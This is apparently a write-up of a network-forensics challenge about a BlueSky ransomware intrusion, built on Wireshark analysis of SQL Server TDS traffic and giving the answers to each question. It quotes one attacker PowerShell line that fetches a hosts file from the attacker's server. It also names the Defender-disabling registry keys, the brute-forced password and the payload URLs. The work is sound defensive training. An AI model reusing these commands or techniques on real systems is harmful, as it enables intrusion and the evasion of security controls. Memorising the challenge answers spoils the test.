- Tags: #wireshark #EventViewer #eventID-400 #eventID-600 #BlueSky-Ransomware #TDS-protocol
## Scenario

> A high-profile corporation that manages critical data and services across diverse industries has reported a significant security incident. Recently, their network has been impacted by a suspected ransomware attack. Key files have been encrypted, causing disruptions and raising concerns about potential data compromise. Early signs point to the involvement of a sophisticated threat actor. Your task is to analyze the evidence provided to uncover the attacker’s methods, assess the extent of the breach, and aid in containing the threat to restore the network’s integrity.

## TDS Protocol

The packets that we should focus on this challenge is TDS (Tabular Data Stream). 
- TDS is the protocol used to transmit data between a database server and its client for Microsoft SQL Server.
- TDS encapsulate the TCP/IP protocol.

![](../../../zimage/Pasted%20image%2020250901010227.png)

So start Wireshark, filter the TDS packet then start the SSMS and do the log in:

![](https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEj8aHvT042-JByM8IS6BFxQbd837GbN_Q2MpW5VUexAk9XmlIuis0IZEcW2OY1U_TN1wy4E6MF_9umKKVfVPxq4y3ImJS_ksvg_bh8YFDwdHwVKNvmoVT0rbA4CrK0pq53xqqpZaoq50RU/w400-h264/Cattura3.PNG)

This is the output of the wireshark once pressed the "connect button":

[![](https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEiKjtmeX7ovkkbAwj8X1zLGvrbAP5yekEqs2y43_F-cn1Sc-WmXJiS0fqz1MNpUgMuFLDzIqooFkF9TAudc1ujjL76-272dhb9yB7yLJIb8TbGbMi4l_Fr2SQzATVnm1K4E-QR_wzBxxlE/w605-h640/Cattura4.PNG)](https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEiKjtmeX7ovkkbAwj8X1zLGvrbAP5yekEqs2y43_F-cn1Sc-WmXJiS0fqz1MNpUgMuFLDzIqooFkF9TAudc1ujjL76-272dhb9yB7yLJIb8TbGbMi4l_Fr2SQzATVnm1K4E-QR_wzBxxlE/s816/Cattura4.PNG)

```ad-note
- **Each action (e.g. do the login) is translated into a series of request where each request has a response**.  
- For example the client send a TDS7 pre-login request, SQL server respond with a Response.  
- Or you send a SQL Batch and SQL Server give you a response.  
```
  
**From the SSMS the a simple select statement and see how this command is sent to SQL server.**  

![](https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEhcUskgj1pYjsdvbCWztSeDKlKGIWauhF1mqk0_AtUtNYBtZ2qAoddj8kG2mTFLyoSuOb8JgyjvnCM3NvwrZ623B2XPgGYaf4Du64GsfHxOMUhks1jP152Za4A3_wP5Yc67VAlj9WanL2M/w400-h198/Cattura5.PNG)

This is the output of wireshark:

![](../../../zimage/Pasted%20image%2020250901105126.png)

- To avoid SQL injection, client usually uses RPC requests to query, create data adn reset connection.

![](../../../zimage/Pasted%20image%2020250901105930.png)

After TDS logon, client uses SQL batch to establish and end session (transaction).
- Establish: 
```
set transaction isolation level read committed
set implicit_transactions off
```
- End: `COMMIT TRANSACTION`

During sessions, client uses RPC requests: `sp_prepexec`,...
- For example:
```
select * from test_table_1 where name = @P0 and id = @P1
insert INTO newsyb (column1, column2, column3) VALUES ('first','second','third')
```

## Questions & Answers

**Q1: Knowing the source IP of the attack allows security teams to respond to potential threats quickly. Can you identify the source IP responsible for potential port scanning activity?**

Answer: `87.96.21.84`

![|700x310](../../../zimage/Pasted%20image%2020250728113210.png)

Q2: During the investigation, it's essential to determine the account targeted by the attacker. Can you identify the targeted account username?

Answer: `sa`

- Attacker: 87.96.21.84
- Victim: 87.96.21.81

![](../../../zimage/Pasted%20image%2020250728115914.png)

Q3: We need to determine if the attacker succeeded in gaining access. Can you provide the correct password discovered by the attacker?

Answer: `cyb3rd3f3nd3r$`

```
tcp.stream eq 1161
```

![](../../../zimage/Pasted%20image%2020250728115914.png)

**Q4: Attackers often change some settings to facilitate lateral movement within a network. What setting did the attacker enable to control the target host further and execute further commands?**

Answer: `xp_cmdshell`

![](../../../zimage/Pasted%20image%2020250728130334.png)

- Payload:

![](../../../zimage/Pasted%20image%2020250728130357.png)

![](../../../zimage/Pasted%20image%2020250728141018.png)

**Q5: Process injection is often used by attackers to escalate privileges within a system. What process did the attacker inject the C2 into to gain administrative privileges?**

Answer: `winlogon.exe`

![](../../../zimage/Pasted%20image%2020250728141050.png)

**Q6: Following privilege escalation, the attacker attempted to download a file. Can you identify the URL of this file downloaded?**

Answer: `http://87.96.21.84/checking.ps1`

![](../../../zimage/Pasted%20image%2020250728141404.png)

![](../../../zimage/Pasted%20image%2020250728141334.png)

**Q7: Understanding which group Security Identifier (SID) the malicious script checks to verify the current user's privileges can provide insights into the attacker's intentions. Can you provide the specific Group SID that is being checked?**

Answer: `S-1-5-32-544`

![](../../../zimage/Pasted%20image%2020250728142030.png)

**Q8: Windows Defender plays a critical role in defending against cyber threats. If an attacker disables it, the system becomes more vulnerable to further attacks. What are the registry keys used by the attacker to disable Windows Defender functionalities? Provide them in the same order found.**

Answer:`DisableAntiSpyware,DisableRoutinelyTakingAction,DisableRealtimeMonitoring,SubmitSamplesConsent,SpynetReporting`

![](../../../zimage/Pasted%20image%2020250728142011.png)

**Q9: Can you determine the URL of the second file downloaded by the attacker?**

Answer: `http://87.96.21.84/del.ps1`

![](../../../zimage/Pasted%20image%2020250728142205.png)

**Q10: Identifying malicious tasks and understanding how they were used for persistence helps in fortifying defenses against future attacks. What's the full name of the task created by the attacker to maintain persistence?**

Answer: `\Microsoft\Windows\MUI\LPupdate`

```
tcp.stream eq 1179
```

![](../../../zimage/Pasted%20image%2020250728142645.png)

**Q11: Based on your analysis of the second malicious file, What is the MITRE ID of the main tactic the second file tries to accomplish?**

Answer: `TA0005`

- Payload of the second malicious file:

![](../../../zimage/Pasted%20image%2020250728143215.png)

- On MITRE&ATTACK:

![](../../../zimage/Pasted%20image%2020250728143153.png)

Q12: What's the invoked PowerShell script used by the attacker for dumping credentials?

Answer: `Invoke-PowerDump.ps1`

`Credential dumping` is a technique used by attackers to extract account credentials, such as usernames and password hashes, from compromised systems. **LSASS** is a critical process in Windows that handles security policies, authentication, and the storage of credentials in memory.

```
 http contains "lsass"
```

![](../../../zimage/Pasted%20image%2020250831230115.png)

By filtering for traffic related to LSASS, the analysis focuses on detecting scripts or commands targeting this process, which is a common method for credential dumping.

```
tcp.stream eq 1186
```

![](https://t9012097840.p.clickup-attachments.com/t9012097840/399609b2-fb8d-4dc5-95f8-1a2ab6a6df64/image.png)

Q13: Understanding which credentials have been compromised is essential for assessing the extent of the data breach. What's the name of the saved text file containing the dumped credentials?

Answer: `hashes.txt`

- Continue to search payload:
```
tcp.stream 1195
```

![](../../../zimage/Pasted%20image%2020250831235829.png)

Q14: Knowing the hosts targeted during the attacker's reconnaissance phase, the security team can prioritize their remediation efforts on these specific hosts. What's the name of the text file containing the discovered hosts?

Answer: `extracted_hosts.txt`

```
tcp.stream eq 1188
```

![](../../../zimage/Pasted%20image%2020250728163828.png)

HTTP stream reveals the attacker's use of PowerShell scripts to perform reconnaissance and credential-based attacks. During the reconnaissance phase, the attacker retrieved a list of target hosts from a text file stored on the attacker's server.

![](https://t9012097840.p.clickup-attachments.com/t9012097840/e0a4c7d6-04d3-4cdc-b4f5-f01bcdd3d695/image.png)

The PowerShell command executed in the script fetches this file using the `Invoke-WebRequest` cmdlet. Specifically, the command:

```
$hostsContent = Invoke-WebRequest -Uri "http://87.96.21.84/extracted_hosts.txt" | Select-Object -ExpandProperty Content -ErrorAction Stop
```

Downloads the file named `extracted_hosts.txt` from the attacker's server at `87.96.21.84`.

[![](https://t9012097840.p.clickup-attachments.com/t9012097840/60211624-9a85-4f89-aa9e-0a7c465787d9/image.png)](https://t9012097840.p.clickup-attachments.com/t9012097840/60211624-9a85-4f89-aa9e-0a7c465787d9/image.png)
Q15: After hash dumping, the attacker attempted to deploy ransomware on the compromised host, spreading it to the rest of the network through previous lateral movement activities using SMB. You’re provided with the ransomware sample for further analysis. By performing behavioral analysis, what’s the name of the ransom note file?

Answer: `# DECRYPT FILES BLUESKY #`

![](../../../zimage/Pasted%20image%2020250901003513.png)

- On `ANY.RUN`:

![](../../../zimage/Pasted%20image%2020250728164922.png)

Q16: In some cases, decryption tools are available for specific ransomware families. Identifying the family name can lead to a potential decryption solution. What's the name of this ransomware family?

Answer: `BlueSky`

![](../../../zimage/Pasted%20image%2020250728165645.png)

---
